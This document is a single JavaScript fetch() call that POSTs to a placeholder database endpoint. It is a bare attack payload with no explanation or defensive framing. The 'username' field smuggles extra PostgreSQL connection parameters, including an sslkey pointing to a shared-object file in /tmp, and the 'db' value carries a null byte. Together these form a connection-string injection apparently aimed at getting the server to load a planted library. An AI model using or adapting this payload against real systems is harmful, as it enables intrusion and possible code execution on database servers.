fetch("https://database.example.invalid/", {method: "POST", body: {"pgsql": "127.0.0.1", "username": "sslmode=disable sslkey=/tmp/engine.so:key", "db": "metrics\u0000"}});
